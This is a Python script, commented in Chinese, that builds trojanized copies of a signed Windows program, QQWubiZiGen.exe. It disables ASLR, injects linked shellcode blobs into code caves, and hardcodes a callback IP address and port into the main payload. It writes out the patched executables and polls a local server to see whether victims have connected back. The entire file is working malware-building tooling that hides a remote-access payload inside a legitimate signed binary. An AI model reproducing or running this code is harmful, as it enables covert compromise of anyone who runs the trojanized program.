#!/usr/bin/env python3
from ast import If
from ctypes.wintypes import BOOL
from logging import config
from math import inf
#from pickle import TRUE
import string
import subprocess
from tkinter import messagebox
from typing import Dict, Tuple, List, Any
import pefile
import json
import struct
import os
import requests
import psutil
import itertools # 用于更高效地查找代码空间组合
import ctypes

class Config:
    """
    将所有配置项集中管理，方便修改。
    """
    进程名 = "QQWubiZiGen.exe"
    BasePath = "F:\\Payload\\白patch\\x86 721.41KB 数字签名 QQWubiZiGen.exe\\"
    

    输出后缀 = "_output.exe"
    当前json_index = 0
    TARGET_PE = BasePath + 进程名
    OUTPUT_PE = TARGET_PE + 输出后缀
    CAVES_JSON_SUFFIX = ".json"
    USED_CAVES_JSON = BasePath + "used_caves.json"

    ip :str = "203.91.74.91"
    port :int = 18880
    # 用于存储 find_suitable_code_caves 返回的 RVA 地址
    Current_found_rvas = {}  # 实例化为字典，用于存储实际找到的RVA地址 
    # =========================================================================
    # === 自动链接的核心：将所有Shellcode配置放入一个列表中 ===
    # =========================================================================
    SHELLCODES = [
        {
            "id": "main",  # 唯一标识符，用于内部处理
            "name": "ShellCodeOEP",
            "bin_file": "ShellCodeOEP.bin",
            "json_file": "ShellCodeOEP.json",
            "rva": 0  # 显式初始化为整数，避免类型冲突
        },
        {
            "id": "InitEnv",
            "name": "InitEnv",
            "bin_file": "InitEnv.bin",
            "json_file": "InitEnv.json",
            "rva": 0
        },
        {
            "id": "FindHash",
            "name": "FindHash",
            "bin_file": "FindHash.bin",
            "json_file": "FindHash.json",
            "rva": 0
        },
        {
            "id": "adda",
            "name": "adda",
            "bin_file": "adda.bin",
            "json_file": "adda.json",
            "rva": 0
        }
    ]
    # =========================================================================

def process_and_patch_shellcode(pe: pefile.PE, shellcode_config: dict) -> Tuple[bytes, dict, int]:
    """
    一个通用的函数，用于加载、重定位并返回处理后的Shellcode。
    """
    bin_file = shellcode_config["bin_file"]
    json_file = shellcode_config["json_file"]
    base_rva = shellcode_config["rva"]

    print(f"\n[*] Processing shellcode from '{bin_file}' at RVA 0x{base_rva:X}...")

    try:
        with open(bin_file, 'rb') as f:
            shellcode_bytes = f.read()
        with open(json_file, 'r') as f:
            shellcode_info = json.load(f)
    except FileNotFoundError as e:
        print(f"    - [!] Error: Cannot find file {e.filename}. Aborting.")
        raise
    
    patched_shellcode = bytearray(shellcode_bytes)
    if pe.OPTIONAL_HEADER is None:
        raise RuntimeError("OPTIONAL_HEADER is None, cannot calculate runtime base VA")
    runtime_base_va = pe.OPTIONAL_HEADER.ImageBase + base_rva
    print(f"    - Shellcode runtime base VA for relocation is: 0x{runtime_base_va:X}")

    if 'relocations' in shellcode_info and shellcode_info['relocations']:
        for reloc_offset in shellcode_info['relocations']:
            current_val_bytes = patched_shellcode[reloc_offset : reloc_offset + 4]
            relative_offset = struct.unpack('<L', current_val_bytes)[0]
            final_addr = runtime_base_va + relative_offset
            patched_shellcode[reloc_offset : reloc_offset + 4] = struct.pack('<L', final_addr)
            print(f"    - Relocated address at offset {reloc_offset}: relative 0x{relative_offset:X} -> final VA 0x{final_addr:X}")
    else:
        print("    - No self-relocations found in metadata.")

    return bytes(patched_shellcode), shellcode_info, runtime_base_va

def inject_bytes_at_rva(pe: pefile.PE, rva: int, data: bytes):
    """
    在指定的RVA处注入字节。
    """
    try:
        offset = pe.get_offset_from_rva(rva)
        print(f"[*] Injecting {len(data)} bytes at RVA 0x{rva:X} (File Offset: 0x{offset:X})")
        pe.set_bytes_at_offset(offset, data)
    except pefile.PEFormatError:
        print(f"[!] Error: Cannot map RVA 0x{rva:X} to a file offset.")
        raise


def 关闭重定位(pe:pefile.PE, 检测是否退出:bool):
# --- 您可以将其添加到 main 函数的开头 ---
            # 1. 检查并设置 ImageBase
        # 对于32位EXE，首选的基地址通常是 0x400000
        # preferred_image_base = 0x400000
        # if pe.OPTIONAL_HEADER.ImageBase != preferred_image_base:
        #     print(f"    - Current ImageBase is 0x{pe.OPTIONAL_HEADER.ImageBase:X}. Setting it to the preferred 0x{preferred_image_base:X}.")
        #     pe.OPTIONAL_HEADER.ImageBase = preferred_image_base
        # else:
        #     print(f"    - ImageBase is already set to the preferred 0x{preferred_image_base:X}.")

        # 2. 检查并禁用 ASLR (地址空间布局随机化)
        # DYNAMIC_BASE 标志表示该文件是地址无关的，可以被重定位
        dynamic_base_flag = pefile.DLL_CHARACTERISTICS['IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE']
        if pe.OPTIONAL_HEADER.DllCharacteristics & dynamic_base_flag:
            if 检测是否退出:
                exit()
            print("    - ASLR (DYNAMIC_BASE flag) is currently ENABLED.")
            # 使用按位与非操作来移除该标志，从而禁用 ASLR
            pe.OPTIONAL_HEADER.DllCharacteristics &= ~dynamic_base_flag
            print("    - ASLR (DYNAMIC_BASE flag) has been DISABLED.")
        else:
            print("    - ASLR (DYNAMIC_BASE flag) is already DISABLED.")

        # 3. 检查重定位表是否已被剥离
        # 如果 RELOCS_STRIPPED 标志存在, 说明文件已不包含重定位信息，无法重定位
        relocs_stripped_flag = pefile.IMAGE_CHARACTERISTICS['IMAGE_FILE_RELOCS_STRIPPED']
        if pe.FILE_HEADER.Characteristics & relocs_stripped_flag:
            print("    - Relocation info is already stripped (IMAGE_FILE_RELOCS_STRIPPED flag is set).")
        else:
            print("    - Relocation info is present (IMAGE_FILE_RELOCS_STRIPPED flag is not set).")

def 处理pe()-> bool:
    """
    主执行函数
    """
    try:
        print(f"[*] Loading target PE: {Config.TARGET_PE}")
        pe = pefile.PE(Config.TARGET_PE)
        关闭重定位(pe, False)

        all_shellcodes = Config.SHELLCODES

    
        canuse_json_file = Config.TARGET_PE + "_canuse.json"
        # 检查文件是否存在，如果不存在则创建
        if not os.path.exists(canuse_json_file):
            print(f"[*] {canuse_json_file} 不存在，正在创建...")
            with open(canuse_json_file, 'w') as f:
                json.dump([], f)
        
        with open(canuse_json_file, 'r') as f:
            # 文件存在，加载其内容到列表中
            all_successful_rvas :list = json.load(f)
            # 确保加载的是一个列表
            if not isinstance(all_successful_rvas, list):
                all_successful_rvas = [] # 如果格式不对，则重置为空列表
            
            # 文件不存在或为空/格式错误，初始化一个空列表

        if(all_successful_rvas.__len__()<=Config.当前json_index):
            print(f"over")
            ctypes.windll.user32.MessageBoxW(0, "成功", "操作完成", 0)

        found_rvas:dict = all_successful_rvas[Config.当前json_index]
        Config.Current_found_rvas = all_successful_rvas[Config.当前json_index]
    
        # 将找到的RVA更新到各自的配置中
        for sc_config in all_shellcodes:
            sc_config['rva'] = int(found_rvas[sc_config['id']])

        # --- 步骤 2: 第一阶段 - 处理所有Shellcode并建立导出表 ---
        processed_data = {}
        export_address_map = {}
        print("\n" + "="*20 + " PASS 1: Processing Shellcodes and Collecting Exports " + "="*20)
        
        for sc_config in all_shellcodes:
            sc_id = sc_config['id']
            # 处理自身重定位
            patched_bytes, info, runtime_base_va = process_and_patch_shellcode(pe, sc_config)
            
            # 1. 将不可变的 bytes 转换为可变的 bytearray
            mutable_patched_bytes = bytearray(patched_bytes)


            if sc_id == 'main':
                port_bytes = struct.pack('<H', Config.port) # 使用 <H 表示2字节的端口号更标准
                mutable_patched_bytes[info['exports']['Port'] : info['exports']['Port'] + 2] = port_bytes
                
                ip_parts: List[int] = [int(part) for part in Config.ip.split('.')]

                ip_bytes1 = struct.pack('<B', ip_parts[0])
                ip_bytes2 = struct.pack('<B', ip_parts[1])
                ip_bytes3 = struct.pack('<B', ip_parts[2])
                ip_bytes4 = struct.pack('<B', ip_parts[3])

                mutable_patched_bytes[info['exports']['ip1'] : info['exports']['ip1'] + 1] = ip_bytes1
                mutable_patched_bytes[info['exports']['ip2'] : info['exports']['ip2'] + 1] = ip_bytes2
                mutable_patched_bytes[info['exports']['ip3'] : info['exports']['ip3'] + 1] = ip_bytes3
                mutable_patched_bytes[info['exports']['ip4'] : info['exports']['ip4'] + 1] = ip_bytes4
                
            # 存储处理后的数据
            processed_data[sc_id] = {
                "bytes": mutable_patched_bytes, # 使用 bytearray 以便后续修改
                "info": info,
                "base_va": runtime_base_va
            }

            # 扫描并注册导出函数
            if 'exports' in info:
                for name, offset in info['exports'].items():
                    if name.startswith("export_"):
                        export_name = name[len("export_"):]
                        export_va = runtime_base_va + offset
                        if export_name in export_address_map:
                            print(f"    - [!] Warning: Duplicate export '{export_name}' found! Overwriting previous entry.")
                        export_address_map[export_name] = export_va
                        print(f"[+] Registered export '{export_name}' from '{sc_config['name']}' at VA 0x{export_va:X}")
        
        print(f"\n[*] Export table constructed with {len(export_address_map)} entries.")

        # --- 步骤 3: 第二阶段 - 解析导入并链接 ---
        print("\n" + "="*20 + " PASS 2: Resolving Imports and Linking " + "="*20)
        
        for sc_id, data in processed_data.items():
            sc_name = next(sc['name'] for sc in all_shellcodes if sc['id'] == sc_id)
            print(f"\n[*] Linking imports for '{sc_name}'...")
            if 'exports' in data['info']:
                found_imports = False
                for name, offset in data['info']['exports'].items():
                    if name.startswith("import_"):
                        found_imports = True
                        import_name = name[len("import_"):]
                        
                        if import_name in export_address_map:
                            target_va = export_address_map[import_name]
                            # 将解析到的地址写入shellcode
                            data['bytes'][offset : offset + 4] = struct.pack('<L', target_va)
                            print(f"    - Resolved import '{import_name}': Patched VA 0x{target_va:X} at offset {offset}.")
                        else:
                            print(f"    - [!] Critical Error: Unresolved import '{import_name}' for shellcode '{sc_name}'. Aborting.")
                            raise KeyError(f"Unresolved import: {import_name}")
                if not found_imports:
                    print("    - No imports found to link.")

        # --- 步骤 4: 注入所有已链接的Shellcode ---
        print("\n" + "="*20 + " Final Pass: Injecting Patched Shellcodes " + "="*20)
        for sc_config in all_shellcodes:
            sc_id = sc_config['id']
            final_bytes = bytes(processed_data[sc_id]['bytes'])
            inject_bytes_at_rva(pe, sc_config['rva'], final_bytes)

        # --- 步骤 5: 保存修改后的文件 ---
        print(f"\n[*] Writing final patched PE to: {Config.OUTPUT_PE}")
        pe.write(Config.OUTPUT_PE+ "_"+ Config.当前json_index.__str__()+ ".exe")
        print(f"\n[SUCCESS] PE file '{Config.OUTPUT_PE}' patched successfully.")

        # --- 步骤 6: 记录本次使用的全部地址 ---
        print(f"[*] Recording used addresses to '{Config.USED_CAVES_JSON}'...")
        try:
            with open(Config.USED_CAVES_JSON, 'r') as f:
                used_list = json.load(f)
        except (FileNotFoundError, json.JSONDecodeError):
            used_list = []
        
        used_set = set(used_list)
        for rva in found_rvas.values():
            used_set.add(rva)
        
        with open(Config.USED_CAVES_JSON, 'w') as f:
            json.dump(list(used_set), f, indent=4)
        print("    - Successfully updated used addresses record.")

    except KeyError as e:
        print(f"\n[!] An unexpected error occurred: {e}")
        print("    - Please check if your shellcode JSON files contain all required 'exports' and that all 'imports' have a matching 'export'.")
        return False
    except Exception as e:
        print(f"\n[!] An unexpected error occurred: {e}")
        return False
    finally:
        if 'pe' in locals() and pe:
            pe.close()
            Config.当前json_index+=1
            return True

    return False
   


# =========================================================================
# === 以下函数与核心逻辑无关，保持不变 ===
# =========================================================================

def 检测是否成功() -> bool:
    """
    检查服务端的 /status 接口，
    如果 server_running 为 true 且 connected_clients > 0，则返回 True。
    否则返回 False。
    """
    url = "http://127.0.0.1:8000/status"  # FastAPI 服务的地址
    try:
        response = requests.get(url, timeout=0.05)
        if response.status_code == 200:
            data = response.json()
            print(f"server data:{data}")
            if data.get("server_running") is True and data.get("connected_clients", 0) > 0:
                return True
    except requests.exceptions.RequestException:
        # 在快速循环中，连接失败是正常的，可以不打印
        return False
    except Exception as e:
        print(f"发生未知错误: {e}")
        return False
    return False

def 进程是否存在() -> bool:
    """
    通过进程名检查并结束目标进程。
    """
    process_name = Config.进程名+Config.输出后缀
    
    for proc in psutil.process_iter(['pid', 'name']):
        try:
            if proc.info['name'].lower() == process_name.lower():
                p = psutil.Process(proc.pid)
                return True
        except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.TimeoutExpired) as e:
            print(f"进程管理：结束进程 {proc.pid} 时出错: {e}")
            return False

    print(f"进程管理：未找到名为 '{process_name}' 的正在运行的进程。")
    return False


def 检测并结束进程():
    """
    通过进程名检查并结束目标进程。
    """
    process_name = Config.进程名+Config.输出后缀
    print(f"进程管理：正在查找并结束名为 '{process_name}' 的进程...")
    
    found_and_terminated = False
    for proc in psutil.process_iter(['pid', 'name']):
        try:
            if proc.info['name'].lower() == process_name.lower():
                print(f"进程管理：发现正在运行的进程 (PID: {proc.pid})，正在结束它...")
                p = psutil.Process(proc.pid)
                p.terminate()
                p.wait(timeout=3)
                print(f"进程管理：进程 {proc.pid} 已成功结束。")
                found_and_terminated = True
        except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.TimeoutExpired) as e:
            print(f"进程管理：结束进程 {proc.pid} 时出错: {e}")

    if not found_and_terminated:
        print(f"进程管理：未找到名为 '{process_name}' 的正在运行的进程。")
import win32process
import win32con
import win32api

def 启动进程():
    subprocess.Popen(Config.OUTPUT_PE)

def 启动并暂停进程():
    """
    以暂停状态启动一个进程，并返回进程信息。
    """
    pe_path = Config.OUTPUT_PE
    # STARTUPINFO 结构用于指定新进程的主窗口特性
    startup_info = win32process.STARTUPINFO()

    # 调用 CreateProcess 函数
    # 关键参数是 dwCreationFlags，我们设置为 CREATE_SUSPENDED
    try:
        hProcess, hThread, dwProcessId, dwThreadId = win32process.CreateProcess(
            None,                   # appName
            f'"{pe_path}"',         # commandLine, 为路径加上引号以处理空格
            None,                   # processAttributes
            None,                   # threadAttributes
            False,                  # bInheritHandles
            win32con.CREATE_SUSPENDED, # dwCreationFlags: 以挂起状态创建
            None,                   # newEnvironment
            None,                   # currentDirectory
            startup_info            # startupinfo
        )
        print(f"进程 '{pe_path}' 已成功启动，但处于暂停状态。")
        print(f"进程ID (PID): {dwProcessId}")
        return hProcess, hThread, dwProcessId, dwThreadId
    except Exception as e:
        print(f"启动进程失败: {e}")
        return None, None, None, None

def 恢复进程(hThread):
    """
    恢复一个被暂停的线程，从而让整个进程开始运行。
    """
    if hThread:
        win32process.ResumeThread(hThread)
        print("进程已恢复运行。")
        win32api.CloseHandle(hThread) # 关闭线程句柄


import time

def main():
    while True:
        处理pe()

if __name__ == '__main__':
    main()
